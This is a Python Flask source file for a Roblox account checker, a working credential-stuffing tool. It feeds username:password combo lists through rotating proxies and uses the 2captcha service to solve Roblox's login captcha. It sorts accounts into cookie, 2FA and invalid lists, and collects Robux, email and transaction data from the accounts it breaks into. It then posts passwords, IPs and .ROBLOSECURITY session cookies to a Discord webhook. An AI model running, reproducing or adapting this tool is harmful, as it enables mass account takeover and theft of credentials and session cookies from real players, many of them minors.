"""
acc_checker.py - Roblox Account Checker FINAL
3 kategori: cookie.txt (langsung masuk) | 2fa.txt (pw valid kena v2l) | invalid.txt (pw salah)
worm shadow — run: python acc_checker.py
"""
from flask import Flask, request, jsonify, send_file
import requests, os, time, json, threading, re, tempfile
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed
from io import BytesIO

app   = Flask(__name__)
jobs  = {}
proxy_pool = []; proxy_lock = threading.Lock(); proxy_idx = 0
BACON_IDS  = {297139738,297140030,297140231,297140482,297140761,297141088,63690008}
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
PUB_HDR = {"User-Agent": UA, "Accept": "application/json"}

# ══ PROXY ═══════════════════════════════
def parse_proxy(line):
    line = line.strip()
    if not line or line.startswith("#"): return None
    if "://" in line: return {"http": line, "https": line}
    p = line.split(":")
    if len(p) == 4:
        url = f"http://{p[2]}:{p[3]}@{p[0]}:{p[1]}"
        return {"http": url, "https": url}
    if len(p) == 2:
        url = f"http://{p[0]}:{p[1]}"
        return {"http": url, "https": url}
    return None

def get_proxy():
    global proxy_idx
    if not proxy_pool: return None
    with proxy_lock:
        p = proxy_pool[proxy_idx % len(proxy_pool)]; proxy_idx += 1
    return p

def load_proxies_text(text):
    global proxy_pool, proxy_idx
    proxy_pool = [p for p in (parse_proxy(l) for l in text.splitlines()) if p]
    proxy_idx  = 0
    return len(proxy_pool)

# ══ CSRF (cached + locked) ══════════════
_csrf_cache = {"token":"","ts":0}
_csrf_lock  = threading.Lock()

def get_csrf(proxies=None, force=False):
    """
    Cache CSRF 50 detik — cegah rate limit waktu banyak worker jalan bersamaan.
    Kalau expire atau force=True → request baru.
    """
    global _csrf_cache
    now = time.time()
    # cek cache dulu
    if not force and _csrf_cache["token"] and (now - _csrf_cache["ts"]) < 50:
        return _csrf_cache["token"]

    with _csrf_lock:
        # double check setelah lock
        if not force and _csrf_cache["token"] and (time.time() - _csrf_cache["ts"]) < 50:
            return _csrf_cache["token"]

        endpoints = [
            "https://auth.roblox.com/v2/logout",
            "https://economy.roblox.com/v1/user/currency",
            "https://accountsettings.roblox.com/v1/email",
        ]
        for ep in endpoints:
            for attempt in range(3):
                try:
                    r = requests.post(ep, headers={
                        "User-Agent":   UA,
                        "Origin":       "https://www.roblox.com",
                        "Referer":      "https://www.roblox.com/",
                        "Content-Type": "application/json",
                    }, proxies=proxies, timeout=12)
                    t = r.headers.get("x-csrf-token","")
                    if t and len(t) > 5:
                        _csrf_cache = {"token": t, "ts": time.time()}
                        return t
                    # rate limited → tunggu
                    if r.status_code == 429:
                        wait = int(r.headers.get("retry-after","10"))
                        print(f"  [csrf] rate limit → wait {wait}s")
                        time.sleep(min(wait+2, 20))
                        continue
                except: pass
                time.sleep(1 + attempt)
        return ""

# ══ CAPTCHA (2captcha) ═══════════════════
ROBLOX_FK = "476068BF-9607-4799-B53D-966BE98E2B81"

def solve_2captcha(api_key):
    """
    Solve Roblox FunCaptcha via 2captcha.
    Harus include surl (Arkose service URL) biar worker bisa solve.
    """
    if not api_key: return None
    try:
        # method 1: new API v2 dengan surl
        body = {
            "clientKey": api_key,
            "task": {
                "type":                    "FunCaptchaTaskProxyless",
                "websiteURL":              "https://www.roblox.com/login",
                "websitePublicKey":        ROBLOX_FK,
                "funcaptchaApiJSSubdomain":"roblox-api.arkoselabs.com",
            }
        }
        r = requests.post("https://api.2captcha.com/createTask", json=body, timeout=12)
        d = r.json()
        print(f"  [captcha] createTask: {d}")

        if d.get("errorId",0) > 0:
            print(f"  [captcha] v2 error: {d.get('errorDescription','')} → coba old API")
            # fallback: old API
            r2 = requests.post("https://2captcha.com/in.php", data={
                "key":       api_key,
                "method":    "funcaptcha",
                "publickey": ROBLOX_FK,
                "surl":      "https://roblox-api.arkoselabs.com",
                "pageurl":   "https://www.roblox.com/login",
                "json":      1,
            }, timeout=12)
            d2 = r2.json()
            print(f"  [captcha] old API: {d2}")
            if d2.get("status") != 1:
                print(f"  [captcha] old API error: {d2.get('request','')}")
                return None
            tid = d2["request"]
            # poll old API
            for i in range(24):
                time.sleep(5)
                rp = requests.get(
                    f"https://2captcha.com/res.php?key={api_key}&action=get&id={tid}&json=1",
                    timeout=10)
                dp = rp.json()
                if dp.get("status") == 1:
                    print(f"  [captcha] solved via old API!")
                    return dp["request"]
                if "ERROR" in str(dp.get("request","")):
                    print(f"  [captcha] poll error: {dp}")
                    return None
            return None

        tid = d.get("taskId")
        if not tid:
            print(f"  [captcha] no taskId in response")
            return None

        print(f"  [captcha] taskId={tid}, polling...")
        for i in range(30):
            time.sleep(5)
            rp = requests.post("https://api.2captcha.com/getTaskResult",
                json={"clientKey":api_key,"taskId":tid}, timeout=10)
            dp = rp.json()
            status = dp.get("status","")
            if i % 3 == 0:
                print(f"  [captcha] poll {i+1} ({(i+1)*5}s): {status}")
            if status == "ready":
                token = dp.get("solution",{}).get("token","")
                print(f"  [captcha] SOLVED! token={token[:20]}...")
                return token
            if dp.get("errorId",0) > 0:
                print(f"  [captcha] error: {dp.get('errorDescription','')}")
                return None
    except Exception as e:
        print(f"  [captcha] exception: {e}")
    return None

# ══ REAL LOGIN ═══════════════════════════
def do_login(username, password, captcha_key=""):
    """
    Returns (session, status, cookie)
    status values:
      valid         → langsung masuk, dapat cookie
      2fa           → password BENAR tapi kena verifikasi 2 langkah
      wrong_password→ password salah
      banned        → akun dibanned
      captcha       → butuh captcha, ga ada solver
      timeout/etc   → error teknis
    """
    proxies     = get_proxy()
    captcha_tok = None

    for attempt in range(5):
        if attempt > 0:
            time.sleep([0,2,4,8,15][attempt])
            proxies = get_proxy()

        # force fresh token tiap attempt ke-2+
        csrf = get_csrf(proxies, force=(attempt>0))
        if not csrf:
            print(f"  [csrf] gagal ambil token attempt {attempt+1}")
            time.sleep(2)
            continue

        s = requests.Session()
        s.headers.update({
            "User-Agent": UA, "Origin": "https://www.roblox.com",
            "Referer": "https://www.roblox.com/login",
            "Content-Type": "application/json", "Accept": "application/json",
            "X-CSRF-TOKEN": csrf,
        })

        body = {"ctype":"Username","cvalue":username,"password":password}
        if captcha_tok:
            body["captchaToken"]    = captcha_tok
            body["captchaId"]       = "ACTION_TYPE_WEB_LOGIN"
            body["captchaProvider"] = "PROVIDER_ARKOSE_LABS"

        try:
            r = s.post("https://auth.roblox.com/v2/login",
                json=body, proxies=proxies, timeout=18)

            # ── sukses langsung ──
            if r.status_code == 200:
                ck = r.cookies.get(".ROBLOSECURITY","")
                if ck: s.cookies.set(".ROBLOSECURITY",ck,domain=".roblox.com")
                return s, "valid", ck

            # ── CSRF expired ──
            if r.status_code == 403:
                nc = r.headers.get("x-csrf-token","")
                if nc and nc != csrf:
                    s.headers["X-CSRF-TOKEN"] = nc
                    r2 = s.post("https://auth.roblox.com/v2/login",
                        json=body, proxies=proxies, timeout=18)
                    if r2.status_code == 200:
                        ck = r2.cookies.get(".ROBLOSECURITY","")
                        if ck: s.cookies.set(".ROBLOSECURITY",ck,domain=".roblox.com")
                        return s,"valid",ck
                    r = r2

            # ── rate limited ──
            if r.status_code == 429:
                wait = int(r.headers.get("retry-after","15"))
                print(f"  [rl] {username} → wait {wait}s")
                time.sleep(min(wait+3,30))
                proxies = get_proxy()
                continue

            # ── parse error code ──
            try:
                errs = r.json().get("errors",[])
                if errs:
                    code  = errs[0].get("code",-1)
                    field = errs[0].get("field","")
                    msg   = errs[0].get("message","")

                    msg_lower = msg.lower()
                    field_lower = field.lower()

                    # debug log
                    print(f"  [err] {username} code={code} field={field} msg={msg[:60]}")

                    # captcha required (berbagai bentuk)
                    is_captcha = (
                        "captcha" in field_lower or
                        "captcha" in msg_lower or
                        "challenge" in msg_lower or
                        "verification" in msg_lower or
                        code == 4  # Roblox captcha code
                    )
                    if is_captcha:
                        if captcha_key and not captcha_tok:
                            print(f"  [captcha] solving {username}...")
                            captcha_tok = solve_2captcha(captcha_key)
                            if captcha_tok: continue
                        return None,"captcha",""

                    # 2FA (password BENAR, tapi kena v2l)
                    if code == 2:
                        twofa_types = []
                        try:
                            body_json = r.json()
                            tvd = body_json.get("twoStepVerificationData",{})
                            if tvd:
                                mt = tvd.get("mediaType","")
                                if mt: twofa_types.append(mt)
                            for err2 in body_json.get("errors",[]):
                                fd = err2.get("fieldData","")
                                if fd: twofa_types.append(str(fd))
                        except: pass
                        twofa_str = ",".join(twofa_types) if twofa_types else "unknown"
                        return None, f"2fa|{twofa_str}", ""

                    # banned / suspended (code 0 tapi msg jelas banned)
                    if code == 0:
                        if any(w in msg_lower for w in ("banned","suspended","moderated","terminated")):
                            return None,"banned",""
                        # code 0 tanpa msg jelas = captcha/block dari Roblox
                        if captcha_key and not captcha_tok:
                            print(f"  [captcha] code0 → solving {username}...")
                            captcha_tok = solve_2captcha(captcha_key)
                            if captcha_tok: continue
                        return None,"blocked",""

                    # wrong password
                    if code in (1,101,11):
                        return None,"wrong_password",""

                    # account locked sementara
                    if code == 3:
                        return None,"temp_locked",""

                    return None,f"err_{code}",""
            except: pass

            return None,f"http_{r.status_code}",""

        except requests.exceptions.Timeout:
            if attempt<4: continue
            return None,"timeout",""
        except requests.exceptions.ProxyError:
            proxies = get_proxy()
            if attempt<4: continue
            return None,"proxy_error",""
        except requests.exceptions.ConnectionError:
            time.sleep(2)
            if attempt<4: continue
            return None,"conn_error",""
        except Exception as e:
            if attempt<4: continue
            return None,str(e)[:25],""

    return None,"max_retries",""

# ══ PUBLIC API ════════════════════════════
def get_uid_public(username):
    try:
        r = requests.post("https://users.roblox.com/v1/usernames/users",
            json={"usernames":[username],"excludeBannedUsers":False},
            headers=PUB_HDR,timeout=8)
        if r.status_code==200:
            d=r.json().get("data",[])
            if d: return d[0].get("id"),d[0].get("name",username)
    except: pass
    return None,username

def get_avatar(uid):
    if not uid: return ""
    try:
        r=requests.get(f"https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds={uid}&size=150x150&format=Png",headers=PUB_HDR,timeout=7)
        if r.status_code==200:
            d=r.json().get("data",[])
            if d: return d[0].get("imageUrl","")
    except: pass
    return ""

def gj(s, url, timeout=8, proxies=None):
    try:
        r=s.get(url,timeout=timeout,proxies=proxies)
        if r.status_code==200: return r.json()
    except: pass
    return None

def get_full_info(session, uid, proxies=None):
    info={"robux":0,"rap":0,"premium":False,"twofa":"Disabled","email":"No","email_status":"None",
          "created":"Unknown","friends":0,"followers":0,"groups":0,"incoming":0,"outgoing":0,
          "pending":0,"no_summary":False,"bacon":False,"voice":"Disabled"}
    try:
        d=gj(session,"https://economy.roblox.com/v1/user/currency",proxies=proxies)
        if d: info["robux"]=d.get("robux",0)
    except: pass
    try:
        d=gj(session,f"https://premiumfeatures.roblox.com/v1/users/{uid}/validate-membership",proxies=proxies)
        info["premium"]=bool(d)
    except: pass
    try:
        d=gj(session,"https://twostepverification.roblox.com/v1/metadata",proxies=proxies)
        if d: info["twofa"]="Enabled" if d.get("twoStepVerificationEnabled") else "Disabled"
    except: pass
    try:
        em=gj(session,"https://accountsettings.roblox.com/v1/email",proxies=proxies)
        if em and em.get("emailAddress"):
            st="Verified" if em.get("verified") else "Pending"
            info["email_status"]=st; info["email"]=f"{st} - {em.get('emailAddress','')}"
    except: pass
    try:
        col=gj(session,f"https://inventory.roblox.com/v1/users/{uid}/assets/collectibles?limit=100",proxies=proxies)
        if col: info["rap"]=sum(i.get("recentAveragePrice",0) or 0 for i in col.get("data",[]))
    except: pass
    try:
        u=gj(session,f"https://users.roblox.com/v1/users/{uid}",proxies=proxies)
        if u and u.get("created"):
            info["created"]=datetime.fromisoformat(u["created"].replace("Z","+00:00")).strftime("%d %b %Y")
    except: pass
    try:
        d=gj(session,f"https://friends.roblox.com/v1/users/{uid}/friends/count",proxies=proxies)
        if d: info["friends"]=d.get("count",0)
    except: pass
    try:
        d=gj(session,f"https://friends.roblox.com/v1/users/{uid}/followers/count",proxies=proxies)
        if d: info["followers"]=d.get("count",0)
    except: pass
    try:
        d=gj(session,f"https://groups.roblox.com/v1/users/{uid}/groups/roles",proxies=proxies)
        if d: info["groups"]=len(d.get("data",[]))
    except: pass
    try:
        tr=gj(session,f"https://economy.roblox.com/v2/users/{uid}/transaction-totals?timeFrame=Year&transactionType=summary",proxies=proxies) or {}
        info["pending"] =tr.get("pendingRobuxTotal",0) or 0
        info["incoming"]=tr.get("incomingRobuxTotal",0) or 0
        info["outgoing"]=abs(tr.get("outgoingRobuxTotal",0) or 0)
        info["no_summary"]=(info["incoming"]+info["outgoing"]+info["pending"])==0
    except: pass
    try:
        wearing=gj(session,f"https://avatar.roblox.com/v1/users/{uid}/currently-wearing",proxies=proxies)
        if wearing: info["bacon"]=bool({a for a in wearing.get("assetIds",[])} & BACON_IDS)
    except: pass
    try:
        d=gj(session,"https://voice.roblox.com/v1/settings",proxies=proxies)
        if d: info["voice"]="Enabled" if d.get("isVoiceEnabled") else "Disabled"
    except: pass
    return info

# ══ 2FA TYPE DETECTOR ════════════════════
TWOFA_MAP = {
    "email":           "Email",
    "authenticatorapp":"Authenticator App (TOTP)",
    "crossdevice":     "Cross-Device (Push)",
    "securitykey":     "Passkey / Security Key",
    "recovery":        "Recovery Code",
}

def parse_2fa_types(raw_str, uid=None):
    """Parse 2FA types from raw string + optionally query Roblox config API"""
    types = []
    if raw_str and raw_str != "unknown":
        for part in raw_str.split(","):
            part = part.strip().lower()
            if part:
                label = TWOFA_MAP.get(part, part.title())
                if label not in types: types.append(label)
    # try public 2FA info if uid known
    if uid:
        try:
            # check account security info (public when uid known)
            r = requests.get(
                f"https://twostepverification.roblox.com/v1/users/{uid}/configuration",
                headers=PUB_HDR, timeout=7)
            if r.status_code == 200:
                methods = r.json().get("methods",[])
                for m in methods:
                    mtype = m.get("mediaType","").lower()
                    enabled = m.get("enabled", True)
                    if enabled:
                        label = TWOFA_MAP.get(mtype, mtype.title())
                        if label and label not in types:
                            types.append(label)
        except: pass
    return types if types else ["Unknown"]

# ══ CHECK ONE ════════════════════════════
def check_one(username, password, ip="", captcha_key=""):
    uid_pub,real_name = get_uid_public(username)
    avatar = get_avatar(uid_pub)

    session,status,cookie = do_login(username,password,captcha_key)

    # ── 2FA: password valid tapi kena v2l ──
    if status.startswith("2fa"):
        # parse tipe 2FA dari status string "2fa|type1,type2"
        twofa_raw = status.split("|",1)[1] if "|" in status else ""
        twofa_types = parse_2fa_types(twofa_raw, uid_pub)
        return {
            "category":    "2fa",
            "valid":       False,
            "username":    real_name,
            "password":    password,
            "ip":          ip,
            "avatar":      avatar,
            "status":      "2fa",
            "twofa_types": twofa_types,
            "userId":      uid_pub or "",
        }

    # ── invalid: password salah / banned / error teknis ──
    if status != "valid":
        return {
            "category": "invalid",
            "valid":    False,
            "username": real_name,
            "password": password,
            "ip":       ip,
            "avatar":   avatar,
            "status":   status,
        }

    # ── valid: langsung masuk, dapat cookie ──
    try:
        auth  = session.get("https://users.roblox.com/v1/users/authenticated",timeout=8).json()
        uid   = auth.get("id",uid_pub)
        uname = auth.get("name",real_name)
    except:
        uid,uname = uid_pub,real_name

    if not avatar and uid: avatar = get_avatar(uid)
    info = get_full_info(session,uid,get_proxy())

    return {
        "category": "cookie",           # langsung masuk
        "valid":    True,
        "username": uname,
        "userId":   uid,
        "password": password,
        "ip":       ip,
        "avatar":   avatar,
        "cookie":   cookie,
        **info,
    }

# ══ PARSE LINE ═══════════════════════════
def parse_line(line):
    line=line.strip()
    if not line or line.startswith("#"): return None,None,None
    sep="|" if "|" in line and ":" not in line else ":"
    p=[x.strip() for x in line.split(sep) if x.strip()]
    if len(p)>=3:
        is_ip=bool(re.match(r'\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}',p[2]))
        return p[0],p[1],(p[2] if is_ip else None)
    if len(p)==2: return p[0],p[1],None
    return None,None,None

# ══ DISCORD ══════════════════════════════
def send_cookie_discord(res, webhook, thread_id=None, tag_everyone=True):
    """Kirim embed + cookie file untuk akun yang langsung masuk"""
    if not webhook: return
    try:
        icon = " \U0001f953" if res.get("bacon") else ""
        spend = str(res.get("outgoing",0))
        if res.get("no_summary") and res.get("outgoing",0)==0: spend = "Hidden"
        embed = {
            "title":     f"\u2705 VALID \u2022 {res['username']}{icon}",
            "color":     0xfbbf24 if res.get("bacon") else 0x4ade80,
            "thumbnail": {"url":res["avatar"]} if res.get("avatar") else {},
            "fields": [
                {"name":"\U0001f464 Username",  "value":f"`{res['username']}` ({res.get('userId','')})", "inline":False},
                {"name":"\U0001f511 Password",  "value":f"`{res['password']}`",        "inline":True},
                {"name":"\U0001f310 IP",        "value":f"`{res['ip'] or 'None'}`",    "inline":True},
                {"name":"\u200b",               "value":"\u200b",                       "inline":True},
                {"name":"\U0001f4b0 Robux",     "value":f"`{res.get('robux',0)}`",     "inline":True},
                {"name":"\U0001f4c8 RAP",       "value":f"`{res.get('rap',0)}`",       "inline":True},
                {"name":"\u23f3 Pending",       "value":f"`{res.get('pending',0)}`",   "inline":True},
                {"name":"\U0001f4e5 Incoming",  "value":f"`{res.get('incoming',0)}`",  "inline":True},
                {"name":"\U0001f4e4 Spent",     "value":f"`{spend}`",                  "inline":True},
                {"name":"\u2b50 Premium",       "value":f"`{res.get('premium',False)}`","inline":True},
                {"name":"\U0001f512 2FA",       "value":f"`{res.get('twofa','Disabled')}`","inline":True},
                {"name":"\U0001f953 Bacon",     "value":f"`{'Yes' if res.get('bacon') else 'No'}`","inline":True},
                {"name":"\U0001f4ca No Summary","value":f"`{'Yes' if res.get('no_summary') else 'No'}`","inline":True},
                {"name":"\U0001f4c5 Created",   "value":f"`{res.get('created','Unknown')}`","inline":True},
                {"name":"\U0001f465 Friends",   "value":f"`{res.get('friends',0)}`",   "inline":True},
                {"name":"\u2764\ufe0f Followers","value":f"`{res.get('followers',0)}`","inline":True},
                {"name":"\U0001f465 Groups",    "value":f"`{res.get('groups',0)}`",    "inline":True},
                {"name":"\U0001f4e7 Email",     "value":f"`{res.get('email','No')}`",  "inline":False},
            ],
            "footer": {"text":f"Account Checker \u2022 Real API | {datetime.now().strftime('%m/%d/%Y %I:%M %p')}"},
            "timestamp": datetime.utcnow().isoformat(),
        }
        with tempfile.NamedTemporaryFile(mode="w",suffix=".txt",delete=False,encoding="utf-8") as f:
            f.write(res["cookie"]); path=f.name
        url = webhook+(f"?thread_id={thread_id}" if thread_id else "")
        payload = {"content":"@everyone" if tag_everyone else "","username":"Account Checker","embeds":[embed]}
        with open(path,"rb") as file:
            requests.post(url,data={"payload_json":json.dumps(payload)},
                files={"file":(f"{res['username']}_cookie.txt",file)},timeout=15)
        os.unlink(path)
    except Exception as e: print("[Discord]",e)

def send_2fa_discord(res, webhook, thread_id=None):
    """Embed untuk akun yang pw valid tapi kena 2FA — tampil tipe v2l"""
    if not webhook: return
    try:
        types = res.get("twofa_types", ["Unknown"])
        types_str = "\n".join(f"\u2022 {t}" for t in types)
        embed = {
            "title":     f"\U0001f512 2FA \u2022 {res['username']}",
            "color":     0xa78bfa,
            "thumbnail": {"url":res["avatar"]} if res.get("avatar") else {},
            "fields": [
                {"name":"\U0001f464 Username","value":f"`{res['username']}`",     "inline":True},
                {"name":"\U0001f194 User ID", "value":f"`{res.get('userId','')}`", "inline":True},
                {"name":"\u200b",             "value":"\u200b",                    "inline":True},
                {"name":"\U0001f511 Password","value":f"`{res['password']}`",     "inline":True},
                {"name":"\U0001f310 IP",      "value":f"`{res['ip'] or 'None'}`","inline":True},
                {"name":"\u200b",             "value":"\u200b",                    "inline":True},
                {"name":"\U0001f512 V2L Aktif","value":types_str or "Unknown",     "inline":False},
            ],
            "footer":{"text":f"Account Checker \u2022 Real API | {datetime.now().strftime('%m/%d/%Y %I:%M %p')}"},
            "timestamp":datetime.utcnow().isoformat(),
        }
        url = webhook+(f"?thread_id={thread_id}" if thread_id else "")
        requests.post(url,headers={"Content-Type":"application/json"},
            json={"username":"Account Checker","embeds":[embed]},timeout=12)
    except Exception as e: print("[Discord 2FA]",e)

def send_summary(webhook, thread_id, totals, n_cookie, n_2fa, n_invalid, elapsed,
                  cookie_list, twofa_list, invalid_list):
    if not webhook: return
    try:
        has_sum = n_cookie - totals["no_summary"]
        embed = {
            "title":       "\U0001f3c1 Job Completed",
            "description": "Account checker selesai — 3 kategori hasil",
            "color":       0x22c55e,
            "fields": [
                {"name":"\U0001f4ca Checking Stats",
                 "value":f"**Input:** {n_cookie+n_2fa+n_invalid}\n**Cookie (langsung masuk):** {n_cookie}\n**2FA (pw valid):** {n_2fa}\n**Invalid (pw salah):** {n_invalid}","inline":False},
                {"name":"\U0001f48e Total Value (cookie.txt only)",
                 "value":f"**Robux:** {totals['robux']}\n**RAP:** {totals['rap']}\n**Pending:** {totals['pending']}","inline":True},
                {"name":"\U0001f4b8 Transaction (Year)",
                 "value":f"**Incoming:** {totals['incoming']}\n**Outgoing:** {totals['outgoing']}","inline":True},
                {"name":"\U0001f465 Social",
                 "value":f"**Friends:** {totals['friends']}\n**Followers:** {totals['followers']}\n**Groups:** {totals['groups']}","inline":True},
                {"name":"\u2b50 Account Status",
                 "value":f"**Premium:** {totals['premium']}\n**Verified Email:** {totals['verified']}\n**Bacon:** {totals['bacon']}","inline":True},
                {"name":"\U0001f4ca Summary",
                 "value":f"**No Summary:** {totals['no_summary']}\n**Has Summary:** {has_sum}","inline":True},
                {"name":"\u23f1\ufe0f Elapsed","value":f"`{elapsed//60:02d}:{elapsed%60:02d}`","inline":False},
            ],
            "footer":{"text":f"Account Checker | {datetime.now().strftime('%d/%m/%Y %H:%M')} | {datetime.now().strftime('%m/%d/%Y %I:%M %p')}"},
            "timestamp":datetime.utcnow().isoformat(),
        }
        url   = webhook+(f"?thread_id={thread_id}" if thread_id else "")
        files = {}
        data  = {"payload_json":json.dumps({"username":"Account Checker","embeds":[embed]})}
        if cookie_list:  files["f1"]=("cookie.txt",  "\n".join(cookie_list).encode())
        if twofa_list:   files["f2"]=("2fa.txt",     "\n".join(twofa_list).encode())
        if invalid_list: files["f3"]=("invalid.txt", "\n".join(invalid_list).encode())
        requests.post(url,data=data,files=files or None,timeout=20)
    except Exception as e: print("[Summary]",e)

# ══ JOB RUNNER ═══════════════════════════
def run_job(job_id,lines,webhook,thread_id,delay,workers,captcha_key,tag_everyone):
    start=time.time(); total=len(lines)
    jobs[job_id]["total"]=total
    # 3 file output
    cookie_list=[]; twofa_list=[]; invalid_list=[]
    bacon_count=0
    totals={k:0 for k in ["robux","rap","pending","incoming","outgoing",
                            "friends","followers","groups","premium","verified","bacon","no_summary"]}

    with ThreadPoolExecutor(max_workers=workers) as ex:
        futs={}
        for line in lines:
            u,p,ip=parse_line(line)
            if u and p:
                futs[ex.submit(check_one,u,p,ip or "",captcha_key)]=(u,p,ip or "")
            else:
                jobs[job_id]["invalid"]+=1; jobs[job_id]["done"]+=1
                jobs[job_id]["results"].append({"category":"invalid","valid":False,"username":"","password":"","ip":"","avatar":"","status":"invalid_format"})

        done=jobs[job_id]["done"]
        for fut in as_completed(futs):
            done+=1; jobs[job_id]["done"]=done
            u,p,ip=futs[fut]
            try: res=fut.result()
            except Exception as e:
                res={"category":"invalid","valid":False,"username":u,"password":p,"ip":ip,"avatar":"","status":str(e)[:25]}

            cat = res.get("category","invalid")

            if cat == "cookie":
                # langsung masuk — update totals
                jobs[job_id]["valid"]+=1
                for k in ["robux","rap","pending","incoming","outgoing","friends","followers","groups"]:
                    totals[k]+=res.get(k,0)
                if res.get("premium"):              totals["premium"]+=1
                if res.get("email_status")=="Verified": totals["verified"]+=1
                if res.get("bacon"):                totals["bacon"]+=1; bacon_count+=1
                if res.get("no_summary"):           totals["no_summary"]+=1
                cookie_list.append(f"{res['username']}:{p}:{res.get('userId','')}")
                jobs[job_id]["results"].append({**res})
                send_cookie_discord(res,webhook,thread_id,tag_everyone)
                b=" [BACON]" if res.get("bacon") else ""
                print(f"[{done}/{total}] COOKIE{b} | {res['username']} | {p} | R:{res.get('robux',0)} | {ip or 'No IP'}")

            elif cat == "2fa":
                # pw valid tapi kena 2FA
                jobs[job_id]["twofa"]+=1
                twofa_list.append(f"{res['username']}:{p}")
                jobs[job_id]["results"].append({**res})
                send_2fa_discord(res,webhook,thread_id)
                print(f"[{done}/{total}] 2FA (PW VALID) | {u} | {p} | {ip or 'No IP'}")

            else:
                # pw salah / banned / error
                jobs[job_id]["invalid"]+=1
                invalid_list.append(f"{u}:{p}")
                jobs[job_id]["results"].append({**res})
                st=res.get("status","invalid")
                print(f"[{done}/{total}] {st.upper():16} | {u} | {p} | {ip or 'No IP'}")

            time.sleep(delay)

    elapsed=int(time.time()-start)
    nc=jobs[job_id]["valid"]; n2=jobs[job_id]["twofa"]; ni=jobs[job_id]["invalid"]
    jobs[job_id].update({
        "finished":True,"elapsed":elapsed,"bacon_count":bacon_count,
        "cookie_list":cookie_list,"twofa_list":twofa_list,"invalid_list":invalid_list,
        **{f"total_{k}":totals[k] for k in ["robux","rap","pending","incoming","outgoing","friends","followers","groups"]},
        "premium_count":totals["premium"],"email_verified":totals["verified"],
        "no_summary_count":totals["no_summary"],
    })
    print(f"\n{'='*55}")
    print(f"  Input:{nc+n2+ni}  Cookie:{nc}  2FA:{n2}  Invalid:{ni}  Bacon:{bacon_count}")
    print(f"  Robux:{totals['robux']}  RAP:{totals['rap']}")
    print(f"  Time: {elapsed//60:02d}:{elapsed%60:02d}")
    print(f"{'='*55}\n")
    send_summary(webhook,thread_id,totals,nc,n2,ni,elapsed,cookie_list,twofa_list,invalid_list)

# ══ ROUTES ═══════════════════════════════
@app.route("/")
def home():
    here=os.path.dirname(os.path.abspath(__file__))
    return open(os.path.join(here,"acc_checker.html"),encoding="utf-8").read()

@app.route("/load-proxies",methods=["POST"])
def load_px():
    text=request.json.get("proxies","")
    n=load_proxies_text(text)
    return jsonify({"loaded":n,"msg":f"{n} proxy dimuat"})

@app.route("/start",methods=["POST"])
def start():
    d=request.json or {}
    text=d.get("combos",""); webhook=d.get("webhook","").strip()
    thread=d.get("thread_id","").strip() or None
    delay=float(d.get("speed",1.5)); workers=int(d.get("concurrent",3))
    captcha_key=d.get("captcha_key","").strip()
    tag_everyone=d.get("tag_everyone",True)
    lines=[l.strip() for l in text.splitlines() if l.strip() and not l.startswith("#")]
    if not lines: return jsonify({"error":"no input"}),400
    jid=str(int(time.time()*1000))
    jobs[jid]={"total":0,"done":0,"valid":0,"twofa":0,"invalid":0,"finished":False,"results":[],"bacon_count":0}
    threading.Thread(target=run_job,args=(jid,lines,webhook,thread,delay,workers,captcha_key,tag_everyone),daemon=True).start()
    return jsonify({"job_id":jid})

@app.route("/status/<jid>")
def status(jid):
    j=jobs.get(jid)
    if not j: return jsonify({"error":"not found"}),404
    return jsonify(j)

@app.route("/download/<jid>/<t>")
def download(jid,t):
    j=jobs.get(jid)
    if not j: return "Not found",404
    content="\n".join(j.get(f"{t}_list",[]))
    return send_file(BytesIO(content.encode()),as_attachment=True,download_name=f"{t}.txt")

if __name__=="__main__":
    port=int(os.environ.get("PORT",5000))
    print(f"\n  Account Checker -> http://localhost:{port}\n")
    app.run(host="0.0.0.0",port=port,debug=False,threaded=True)

  
